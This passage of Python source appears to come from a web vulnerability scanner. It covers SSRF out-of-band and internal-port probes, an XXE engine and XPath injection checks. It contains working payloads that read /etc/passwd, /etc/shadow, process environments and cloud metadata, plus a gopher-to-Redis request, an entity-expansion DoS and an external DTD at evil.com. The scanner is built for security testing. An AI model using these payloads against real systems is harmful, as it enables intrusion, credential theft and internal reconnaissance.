            attack_url = build_attack_url(url, param, oob_url, parsed_query)
            try:
# Prohibit following redirection: if the target reflects the url/redirect parameter into Location

                resp = await async_get(attack_url, session=session, timeout=10, no_retry=True, allow_redirects=False)
# OOB does not depend on response echo: as long as the request is processed by the server
                if isinstance(resp, tuple):
                    oob_records.append((oob_url, resp[0]))
            except Exception as e:  # noqa: BLE001 - T15: Fault-tolerant path, single point of failure must not interrupt the main process
                logger.debug(f"SSRF OOB 请求失败 {oob_url}: {e}")

        if not oob_records:
            return None


        try:
            interactions = await asyncio.wait_for(
                get_interactsh_poll(interactsh_domain, timeout=8,
                                    target=_oob_target), timeout=10
            )
        except Exception as e:  # noqa: BLE001 - T15: Fault-tolerant path, single-point exceptions must not interrupt the main process
            logger.debug(f"SSRF OOB 轮询失败: {e}")
            interactions = []

        for inter in interactions:
            if not isinstance(inter, dict):
                continue
            raw = str(inter.get("raw-request", ""))
            details = str(inter.get("q-type", "")) + " " + str(inter.get("protocol", ""))
            if scan_id in raw or scan_id in details:
                return {
                    'url': url,
                    'parameter': param,
                    'payload': oob_url,
                    'type': f'SSRF-OOB盲打确认({desc})',
                    'severity': 'High',
                    'engine_confidence': '高',
                    'confidence': 'high',
                    'evidence': (
                        f"Interactsh 命中 scan_id={scan_id}（{'DNS' if inter.get('q-type') else 'HTTP'}回调）: "
                        f"{raw[:200]}"
                    ),
                    'diff_ratio': 0.9,
                    'oob_confirmed': True,
                    'method': 'oob_ssrf'
                }



        if not oob_records:
            return None
        _pending = {
            'url': url,
            'parameter': param,
            'payload': oob_records[0][0],
            'type': 'SSRF-OOB盲打待确认(DNS/HTTP外带)',
            'severity': 'Medium',
            'engine_confidence': '中（待OOB确认）',
            'confidence': 'low',
            'evidence': (
                f"已向参数 {param} 注入 Interactsh 探测域名，等待 DNS/HTTP 回调"
                f"（scan_id={scan_id}）"
            ),
            'diff_ratio': 0.3,
            'oob_pending': True,
            'oob_scan_id': scan_id,
            'oob_domain': interactsh_domain,
            'method': 'oob_ssrf'
        }
        # Zero callback => not a vulnerability. The object is kept (the late-confirm
        # poller still needs it by oob_pending) but a review entry is logged so the
        # signal survives even when the finding is filtered downstream.
        record_pending_review(
            _pending,
            extra={"gate": "oob_no_callback",
                   "oob_scan_id": scan_id,
                   "interactsh_domain": str(interactsh_domain or "")},
        )
        return _pending


# ============================================================
# ============================================================

    async def scan_internal_ports(
        self,
        url: str,
        param: str,
        parsed_query: str,
        session,
        ports: List[int] = None
    ) -> List[Dict]:
        """
        通过 SSRF 扫描内网端口

        参数:
            url: 目标 URL
            param: SSRF 参数名
            parsed_query: 原始查询字符串
            session: aiohttp ClientSession
            ports: 要扫描的端口列表
        """
        if ports is None:
            ports = list(self._DEFAULT_INTERNAL_PORTS)

        findings = []

# ==========================================================================
# 2026-11-08 Criteria rewritten (Reported evidence of incident: 'Internal Service Discovery' class not reproducible in 70 entries)
# ==========================================================================
#
# Now, three conditions must be met simultaneously:





#





        control_text = await self._control_probe_text(url, param, parsed_query, session)

        for port in ports:
            payload = f"http://127.0.0.1:{port}"
            test_url = build_attack_url(url, param, payload, parsed_query)

            try:
                resp = await async_get(test_url, session=session, timeout=5)

                if isinstance(resp, tuple):
                    status, text = resp[0], resp[1]
                else:
                    status, text = resp.status, await resp.text()

                text = text if isinstance(text, str) else ""


                if not is_server_output(status, text):
                    self.log_debug(f"内网端口 {port}: 非服务端响应 (status={status})，跳过")
                    continue


                if control_text is not None and text == control_text:
                    self.log_debug(f"内网端口 {port}: 与对照端口响应完全相同 ⇒ 回显，不判")
                    continue

# ② Must obtain echo features that can only come from internal network targets
                evidence_hit = self._ssrf_reply_evidence(text, payload)
                if not evidence_hit:
                    self.log_debug(
                        f"内网端口 {port}: status={status} 但无内网回显特征 "
                        f"⇒ 不足以证明出站（回显/长度变化不算），不判")
                    continue

                service = self._detect_service_by_banner(text, port)
                findings.append({
                    'url': url,
                    'parameter': param,
                    'payload': payload,
                    'port': port,
                    'service': service,
                    'type': f'SSRF-内网服务发现({service})',
                    'engine_confidence': '高',
                    'confidence': 'high',
                    'evidence': (
                        f"端口 {port} 的回显含内网目标特征 `{evidence_hit}`，"
                        f"且与对照端口响应不同 —— 服务端确实发起了对该端口的请求"
                    ),
                    'diff_ratio': 0.5,
                    'ssrf_reply_evidence': evidence_hit,
                })
            except Exception:  # noqa: BLE001 - T15: Fault-tolerant path, single-point exceptions must not interrupt the main process
                logger.debug("suppressed exception (engine audit)")

        return self._apply_tool_backing_ssrf(findings, url)

    def _apply_tool_backing_ssrf(self, findings: List[Dict], url: str) -> List[Dict]:
        """给 OOB 类 SSRF finding 附上工具出处（不改档位、不新增条目）。

        tool_upgrades 按 target（url 的 origin）查索引；绝不能传 None——
        origin_key(None) 会落到同一个桶，反而污染其它目标的查询。
        """
        try:
            from vulnclaw.core.tool_judges import tool_upgrades
            _hits = tool_upgrades(
                url,
                template_any=self.NUCLEI_TEMPLATE_IDS,
                require_slices=self.NUCLEI_REQUIRED_SLICES,
                type_prefix="Nuclei", source="nuclei",
            )
        except Exception as _tb:  # noqa: BLE001 - 背书失败不得影响引擎结论
            self.log_debug(f"SSRF 工具背书查询失败（忽略）: {_tb}")
            return findings
        if not _hits:
            return findings
        _hit = _hits[0]
        for row in findings:
            t = str(row.get("type") or "")
            # 只背书 OOB/交互确认类（模板测的就是"参数外带回连"这一件事）
            if "OOB" in t or "外带" in t or "回连" in t:
                row.setdefault("judged_by", str(_hit.get("judged_by") or "tool:nuclei"))
                row.setdefault("template_id", "oob-param-based-interaction")
                row.setdefault("tool_severity", str(_hit.get("severity") or ""))
        return findings

    _DEFAULT_INTERNAL_PORTS = (22, 80, 443, 3306, 5432, 6379, 27017, 9200, 9092, 2181, 11211)


    _CONTROL_PORT = 6553

    async def _control_probe_text(
        self, url: str, param: str, parsed_query: str, session,
    ) -> Optional[str]:
        """取对照端口的响应体，作为「页面在回显参数」的基线。

        对照不通（服务端报错/超时）时返回 None —— 此时无法做同形比对，
        判据退化为「仍须有 `_ssrf_reply_evidence` 真特征」，不会因此放宽。
        """
        try:
            payload = f"http://127.0.0.1:{self._CONTROL_PORT}"
            ctrl_url = build_attack_url(url, param, payload, parsed_query)
            resp = await async_get(ctrl_url, session=session, timeout=5)
            if isinstance(resp, tuple):
                status, text = resp[0], resp[1]
            else:
                status, text = resp.status, await resp.text()
            text = text if isinstance(text, str) else ""
            if not is_server_output(status, text):
                return None
            return text
        except Exception:  # noqa: BLE001 - Main determination not blocked by comparison failure
            return None

    def _detect_service_by_banner(self, text: str, port: int) -> str:
        """根据 Banner 和端口检测服务类型"""
        text_lower = text.lower()


        port_service_map = {
            22: 'SSH',
            3306: 'MySQL',
            5432: 'PostgreSQL',
            6379: 'Redis',
            27017: 'MongoDB',
            9200: 'Elasticsearch',
            9092: 'Kafka',
            2181: 'Zookeeper',
            11211: 'Memcached',
            80: 'HTTP',
            443: 'HTTPS',
            8080: 'HTTP-Alt',
        }


        banner_map = {
            'ssh': 'SSH',
            'mysql': 'MySQL',
            'postgresql': 'PostgreSQL',
            'redis': 'Redis',
            'mongodb': 'MongoDB',
            'elasticsearch': 'Elasticsearch',
            'kafka': 'Kafka',
            'zookeeper': 'Zookeeper',
            'memcached': 'Memcached',
        }

        for banner, service in banner_map.items():
            if banner in text_lower:
                return service





        file_map = {
            "root:x:0:0": "Linux-/etc/passwd",
            "[fonts]": "Windows-win.ini",
            "ssh-2.0-": "SSH",
        }
        for sign, service in file_map.items():
            if sign in text_lower:
                return service

        return 'Unknown'


class XXEEngine(BaseEngine):
    name = "xxe"
    description = "XXE XML外部实体注入检测引擎"

    priority_params = [
        "xml", "data", "payload", "body", "content",
        "soap", "wsdl", "xsd", "dtd", "entity",
        "document", "request", "message", "envelope"
    ]

    payloads = [
        ('<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><root>&xxe;</root>', "Linux passwd"),
        ('<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "file:///etc/hosts">]><root>&xxe;</root>', "Linux hosts"),
        ('<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "file:///etc/shadow">]><root>&xxe;</root>', "Linux shadow"),
        ('<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "file:///c:/windows/win.ini">]><root>&xxe;</root>', "Windows win.ini"),
        ('<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "file:///c:/windows/system32/drivers/etc/hosts">]><root>&xxe;</root>', "Windows hosts"),
        ('<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "file:///proc/self/environ">]><root>&xxe;</root>', "Linux environ"),
        ('<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "http://127.0.0.1:80/">]><root>&xxe;</root>', "内网HTTP探测"),
        ('<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">]><root>&xxe;</root>', "AWS元数据探测"),
        ('<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "http://metadata.google.internal/">]><root>&xxe;</root>', "GCP元数据探测"),
        ('<?xml version="1.0"?><!DOCTYPE root [<!ENTITY % xxe SYSTEM "file:///etc/passwd">%xxe;]><root/>', "参数实体-passwd"),
        ('<?xml version="1.0"?><!DOCTYPE root [<!ENTITY % xxe SYSTEM "http://127.0.0.1:80/">%xxe;]><root/>', "参数实体-HTTP"),
        ('<?xml version="1.0"?><!DOCTYPE root SYSTEM "http://evil.com/xxe.dtd"><root>&xxe;</root>', "外部DTD"),
        ('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><root>&xxe;</root>', "UTF-8编码"),
        ('<?xml version="1.0" encoding="UTF-16"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><root>&xxe;</root>', "UTF-16编码"),
        ('<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "php://filter/read=convert.base64-encode/resource=/etc/passwd">]><root>&xxe;</root>', "PHP Base64编码"),
        ('<root xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include href="file:///etc/passwd"/></root>', "XInclude passwd"),
        ('<root xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include href="http://127.0.0.1:80/"/></root>', "XInclude HTTP"),
        ('<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "http://{{interactsh-domain}}">]><root>&xxe;</root>', "SSRF外带"),
        ('<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "gopher://127.0.0.1:6379/_*2%0d%0a$4%0d%0ainfo%0d%0a">]><root>&xxe;</root>', "gopher协议-Redis"),
        ('<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa">]><root>&xxe;&xxe;&xxe;&xxe;&xxe;&xxe;&xxe;&xxe;&xxe;&xxe;</root>', "实体爆炸-DoS"),
        ('<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "file:///nonexistent">]><root>&xxe;</root>', "错误信息探测"),
        ('<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "http://127.0.0.1:9999/">]><root>&xxe;</root>', "端口探测"),
    ]

# ==========================================================================
# 2026-11-08 Rewritten (Reported evidence of incident: XXE entries 100% not reproducible)
# ==========================================================================





    XXE_INDICATORS = [
        'root:x:0:0', 'root:*:0:0', 'nobody:x:', 'daemon:/usr/sbin',
        'bin/bash', '[boot loader]', '[operating systems]',
        'Windows Registry', 'HKEY_LOCAL_MACHINE',
        'DB_PASSWORD=', 'SECRET_KEY=',
        'java.io.FileNotFoundException',
        'Cannot find the declaration of element',
        'ami-id', 'instance-id', 'iam/security-credentials',
        'computeMetadata', 'metadata.google.internal',
    ]



# Typical: After Java disables DOCTYPE, it returns "DOCTYPE is disallowed when the feature"
# http://apache.org/xml/features/disallow-doctype-decl set to true"，
    SAFE_XXE_REJECTION_MARKERS = [
        'disallow-doctype',
        'doctype is disallowed',
        'doctype is not allowed',
        'doctype is forbidden',
        'doctype disabled',
        'external entities are disabled',
        'entity expansion disabled',
        'xxe protection',
    ]

    @classmethod
    def _is_safe_xxe_rejection(cls, text: str) -> bool:
        if not text:
            return False
        t = text.lower()
        return any(m in t for m in cls.SAFE_XXE_REJECTION_MARKERS)

    async def check(
        self,
        url: str,
        param: str,
        normal_resp: Tuple[int, str, Dict],
        parsed_query: str,
        session,
        **kwargs
    ) -> Optional[Dict]:
        if isinstance(normal_resp, tuple):
            _normal_status, normal_text = normal_resp[0], normal_resp[1]
        else:
            _normal_status, normal_text = normal_resp.status, await normal_resp.text()

        compliant = kwargs.get('compliant', False)
        is_static = kwargs.get('is_static', False)
        interactsh_domain = kwargs.get('interactsh_domain', None)

        if not await self._is_xml_target(url, param, normal_text, session):
            self.log_debug(f"目标 {url} 不像是 XML 接口，跳过 XXE 检测")
            return None

        payloads = self.reorder_payloads_by_param(param)

        if interactsh_domain:
            processed_payloads = []
            for payload, desc in payloads:
                if '{{interactsh-domain}}' in payload:
                    new_payload = payload.replace('{{interactsh-domain}}', interactsh_domain)
                    processed_payloads.append((new_payload, f"{desc}(外带)"))
                else:
                    processed_payloads.append((payload, desc))
            payloads = processed_payloads

        if is_static:
            payloads = payloads[:8]

# ==========================================================================
# ==========================================================================
# ==========================================================================




        _benign_xml = '<?xml version="1.0"?><root>vulnclaw_benign_probe</root>'
        _benign_text = None
        try:
            if '?' in url or param:
                _b_url = build_attack_url(url, param, _benign_xml, parsed_query)
                _b_resp = await async_get(
                    _b_url, session=session,
                    headers={'Content-Type': 'application/xml'},
                    timeout=settings.timeout,
                )
            else:
                _b_resp = await async_post(
                    url, data=_benign_xml,
                    headers={'Content-Type': 'application/xml'},
                    session=session, timeout=settings.timeout,
                )
            if isinstance(_b_resp, tuple):
                _b_st, _b_tx = _b_resp[0], _b_resp[1]
            else:
                _b_st, _b_tx = _b_resp.status, await _b_resp.text()
            if is_server_output(_b_st, _b_tx):
                _benign_text = _b_tx if isinstance(_b_tx, str) else None
        except Exception:  # noqa: BLE001 - Main determination not blocked by comparison failure (criteria degraded to stronger requirements)
            _benign_text = None

        for payload, desc in payloads:
            if compliant:
                await asyncio.sleep(0.3)

            content_types = [
                'application/xml',
                'text/xml',
                'application/soap+xml',
                'application/x-www-form-urlencoded',
            ]

            for content_type in content_types[:2]:
                try:
                    headers = {'Content-Type': content_type}

                    if '?' in url or param:
                        attack_url = build_attack_url(url, param, payload, parsed_query)
                        resp = await async_get(attack_url, session=session, headers=headers, timeout=settings.timeout)
                    else:

                        resp = await async_post(
                            url,
                            data=payload,
                            headers=headers,
                            session=session,
                            timeout=settings.timeout
                        )
# If POST fails, try JSON format
                        if isinstance(resp, tuple) and resp[0] >= 400:
                            json_payload = {"xml": payload}
                            resp = await async_post(
                                url,
                                json=json_payload,
                                headers={'Content-Type': 'application/json'},
                                session=session,
                                timeout=settings.timeout
                            )

                    if isinstance(resp, tuple):
                        status, text = resp[0], resp[1]
                    else:
                        status, text = resp.status, await resp.text()

                    waf_type = await self.detect_waf(text)
                    if waf_type:
                        self.log_debug(f"检测到 WAF ({waf_type})，尝试绕过...")
                        bypass_result = await self.try_waf_bypass(
                            url, param, payload, parsed_query, session,
                            waf_type, normal_resp
                        )
                        if bypass_result:
                            return bypass_result
                        continue

                    if not is_server_output(status, text):
                        self.log_debug(f"XXE: 非服务端响应 (status={status})，跳过")
                        continue



                    if _benign_text is not None and text == _benign_text:
                        self.log_debug(
                            f"XXE: 与良性 XML 对照响应完全相同 ⇒ 回显，不判 ({desc})")
                        continue

                    if self._has_xxe_indicator(text, payload):


# Security reinforcement response (Explicitly disable DOCTYPE/external entities) itself contains "DOCTYPE"
                        if self._is_safe_xxe_rejection(text):
                            self.log_debug(
                                "响应为安全拒绝语义（DOCTYPE/外部实体被禁用），跳过 XXE 判定"
                            )
                            continue
                        evidence = self._extract_xxe_evidence(text, payload)
                        return {
                            'url': url,
                            'parameter': param,
                            'payload': payload,
                            'type': f'XXE({desc})',
                            'engine_confidence': '高',
                            'confidence': 'high',
                            'evidence': evidence,
                            'diff_ratio': 0.5
                        }

# And must be different from benign comparison (otherwise, it encodes our own payload back).

                    if self._is_base64_content(text) and not is_likely_reflection(text, payload):
                        if _benign_text is None or text != _benign_text:
                            return {
                                'url': url,
                                'parameter': param,
                                'payload': payload,
                                'type': f'XXE-Base64编码({desc})',
                                'engine_confidence': '高',
                                'confidence': 'high',
                                'evidence': f"检测到 Base64 编码内容: {text[:100]}...",
                                'diff_ratio': 0.5,
                                'base64_encoded': True
                            }





# 2026-10-28 Deleted once due to the same reason). Length change can only be a clue,

                except Exception as e:  # noqa: BLE001 - T15: Fault-tolerant path, single-point exceptions must not interrupt the main process
                    self.log_debug(f"XXE 检测异常 {param}: {e}")

        return None

    async def _is_xml_target(self, url: str, param: str, normal_text: str, session) -> bool:
        xml_params = ['xml', 'data', 'payload', 'soap', 'wsdl', 'xsd', 'dtd']
        if any(p in param.lower() for p in xml_params):
            return True

        try:
            resp = await async_get(url, session=session, timeout=5)
            if isinstance(resp, tuple):
                headers = resp[2] if len(resp) > 2 else {}
            else:
                headers = resp.headers
            content_type = headers.get('Content-Type', '')
            if 'xml' in content_type.lower() or 'soap' in content_type.lower():
                return True
        except Exception:  # noqa: BLE001 - T15: Fault-tolerant path, single-point exceptions must not interrupt the main process
            logger.debug("suppressed exception (engine audit)")

        if normal_text and ('<?xml' in normal_text or '<soap' in normal_text.lower()):
            return True

        return False

    def _has_xxe_indicator(self, text: str, payload: str = "") -> bool:
        """响应里是否有**非回声**的 XXE 特征。

        2026-11-08：必须传 payload —— 目标把 XML 原样回显时（`<textarea><?xml...`）
        响应里当然会出现 XML 关键字与实体名，那不是解析证据。这里统一走
        `find_signature_outside_payload`（区间排除法），只认落在反射区间之外的命中。
        """
        if not text:
            return False
        return bool(find_signature_outside_payload(text, self.XXE_INDICATORS, payload))

    def _extract_xxe_evidence(self, text: str, payload: str) -> str:
        file_indicators = ['root:', 'nobody:', 'daemon:', 'bin:', 'sys:', 'games:', 'man:', 'lp:', 'mail:', 'news:']
        for indicator in file_indicators:
            if indicator in text:
                lines = text.split('\n')
                for line in lines:
                    if indicator in line:
                        return line[:200]

        error_indicators = ['java.io.FileNotFoundException', 'No such file', 'Connection refused']
        for indicator in error_indicators:
            if indicator in text:
                start = max(0, text.find(indicator) - 20)
                end = min(len(text), text.find(indicator) + 100)
                return text[start:end]

        return text[:200]

    def _is_base64_content(self, text: str) -> bool:
        base64_pattern = r'^[A-Za-z0-9+/=]+$'
        lines = text.split('\n')
        base64_lines = 0
        for line in lines:
            line = line.strip()
            if len(line) > 20 and re.match(base64_pattern, line):
                base64_lines += 1
                if base64_lines > 3:
                    return True
        return False

    async def check_xpath_injection(
        self,
        url: str,
        param: str,
        normal_resp: Tuple[int, str, Dict],
        parsed_query: str,
        session
    ) -> Optional[Dict]:
        if not await self._is_xml_target(url, param, normal_resp[1] if isinstance(normal_resp, tuple) else '', session):
            return None

        xpath_payloads = [
            ("' OR '1'='1", "XPath OR注入"),
            ("' OR 1=1 OR '1'='1", "XPath OR注入2"),
            ("' or 'a'='a", "XPath OR注入3"),
            ("']|//*|/*|//*", "XPath Union"),
            ("'] | //* | /*", "XPath Union2"),
            ("' and 1=1 and '1'='1", "XPath AND注入"),
            ("' and 1=2 and '1'='1", "XPath AND注入2"),
            ("' or position()=1", "XPath位置注入"),
            ("' or count(/*)=1", "XPath计数注入"),
            ("' or substring(//user[1]/password,1,1)='a", "XPath布尔盲注"),
        ]

        for payload, desc in xpath_payloads:
            attack_url = build_attack_url(url, param, payload, parsed_query)

            try:
                resp = await async_get(attack_url, session=session, timeout=settings.timeout)
                if isinstance(resp, tuple):
                    status, text = resp[0], resp[1]
                else:
                    status, text = resp.status, await resp.text()

                xpath_errors = [
                    'XPath', 'xpath',
                    'Invalid predicate',
                    'Invalid expression',
                    'Axis name',
                    'Invalid token',
                    'Unclosed',
                ]

                for error in xpath_errors:
                    if error.lower() in text.lower():
                        return {
                            'url': url,
                            'parameter': param,
                            'payload': payload,
                            'type': f'XPath注入({desc})',
                            'engine_confidence': '高',
                            'evidence': f"检测到 XPath 错误: {error}",
                            'diff_ratio': 0.5
                        }

                has_diff, diff_ratio = self.has_response_diff(
                    normal_resp,
                    (status, text, {}),
                    threshold=0.2
                )
                if has_diff:
                    return {
                        'url': url,
                        'parameter': param,
                        'payload': payload,
                        'type': f'XPath注入-疑似({desc})',
                        'engine_confidence': '中',
                        'evidence': f"响应长度异常变化 {diff_ratio:.1%}",
                        'diff_ratio': diff_ratio
                    }

            except Exception as e:  # noqa: BLE001 - T15: Fault-tolerant path, single-point exceptions must not interrupt the main process
                self.log_debug(f"XPath 检测异常: {e}")

        return None


